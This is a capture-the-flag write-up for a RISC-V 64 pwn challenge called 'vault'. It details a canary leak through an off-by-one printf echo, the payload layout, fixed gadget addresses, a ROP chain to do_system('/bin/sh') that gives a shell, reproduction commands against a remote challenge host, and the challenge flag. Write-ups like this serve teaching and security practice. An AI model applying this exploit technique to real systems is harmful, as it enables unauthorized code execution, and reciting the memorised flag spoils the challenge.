# PWN#Epsilon — "vault"

## Category
Pwn (RISC-V 64 stack overflow → ret2system)

## Summary
`vault` is a **statically linked, stripped RISC-V 64 (RV64GC) ELF**. Its
`vault()` routine reads a name into a 64-byte stack buffer with
`read(0, buf, 0x41)` and echoes it with `printf("Hello, %s", buf)`. Because the
65th byte overwrites the low byte of the glibc stack canary (whose LSB is
`\0`), the `%s` echo continues past the canary and leaks the remaining 7 canary
bytes — defeating the stack protector. A second `read(0, buf, 0xc8)` then
overflows the buffer; restoring the leaked canary and overwriting the saved
`ra` with a ROP chain gives `do_system("/bin/sh")` and an interactive shell.

The binary is non-PIE (`ET_EXEC` at `0x10000`), so all gadget/function/string
addresses are fixed.

## Steps
1. **Triage** — `file vault` → `ELF 64-bit LSB executable, UCB RISC-V, RVC,
   double-float ABI, statically linked, stripped`. No `qemu-riscv64` on the box,
   so `apt-get download qemu-user && dpkg-deb -x` gives a userspace emulator
   without root. QEMU 11.1 refuses the `PT_RISCV_ATTRIBUTES` program header
   (`Exec format error`); patching that phdr `p_type` to `PT_NULL` in a copy
   makes it runnable locally (the code is unchanged).
2. **Reverse `main`** (`0x10698`) — it calls `setvbuf(stdin/stdout/stderr,
   NULL, _IONBF, 0)` (unbuffered I/O) and then the vault routine at `0x10608`:
   - `read(0, buf=s0-0x58, 0x41)` then `printf("Hello, %s", buf)`
   - `read(0, buf, 0xc8)` then `puts("Message received.")`
   - stack canary at `s0-0x18`, saved `s0` at `s0-0x10`, saved `ra` at `s0-0x8`
   - frame is `0x60`, so the buffer starts at `sp+8`, i.e. **64 bytes below the
     canary** and **80 bytes below saved `ra`**.
3. **Leak the canary** — send 65 non-NUL bytes as the name. Byte 65 overwrites
   `canary[0]` (`0x00`) with a non-zero byte, so `printf("%s")` prints
   `64 filler + byte65 + canary[1..7] + ...` until the next NUL.
   `canary = b"\x00" + leak[65:72]`.
4. **Find gadgets / targets** (fixed addresses):
   - `/bin/sh` string in `.rodata` @ `0x52ab8`
   - `do_system` @ `0x10f6a` (`system()` wrapper at `0x112ee`; the `/bin/sh` and
     `exit 0` references at `0x1104e`/`0x112f4` identify glibc's `system.c`)
   - pop-a0 gadget @ `0x4df9e`: `ld a0,0x18(sp); ld ra,0x28(sp); addi sp,sp,0x30; ret`
5. **Overflow + ROP** — second payload:
   `"B"*64 + canary + p64(s0) + p64(0x4df9e) + [pad,pad,pad, p64(0x52ab8),
   pad, p64(0x10f6a)]` (136 bytes ≤ 200 read). `do_system` executes
   `/bin/sh -c "/bin/sh"` with the socket as stdio.
6. **Shell** — `cat /flag/flag.txt` → flag (also exported in `$FLAG`).

## Reproduce
```bash
# remote
python3 CTF-african/pwn-2/solve.py --host 169.58.126.107 --port 5003

# local (patched-header copy under qemu-user)
cd /tmp/opencode
apt-get download qemu-user && dpkg-deb -x qemu-user_*.deb qroot
python3 - <<'EOF'
import struct
d = bytearray(open('/home/tong/ctf-repo/CTF-african/pwn-2/vault','rb').read())
struct.pack_into('<I', d, 64, 0)   # PT_RISCV_ATTRIBUTES -> PT_NULL (qemu 11.1 quirk)
open('v2','wb').write(d)
EOF
python3 CTF-african/pwn-2/solve.py --binary /tmp/opencode/v2 \
  --qemu /tmp/opencode/qroot/usr/bin/qemu-riscv64
```
The solver retries on the ~3% chance that one of canary bytes 1–7 is `0x00`
(which would truncate the `%s` leak).

## Flag
CTF{d45cfcb9f43f7d1a28b2f678b0b5c72f}
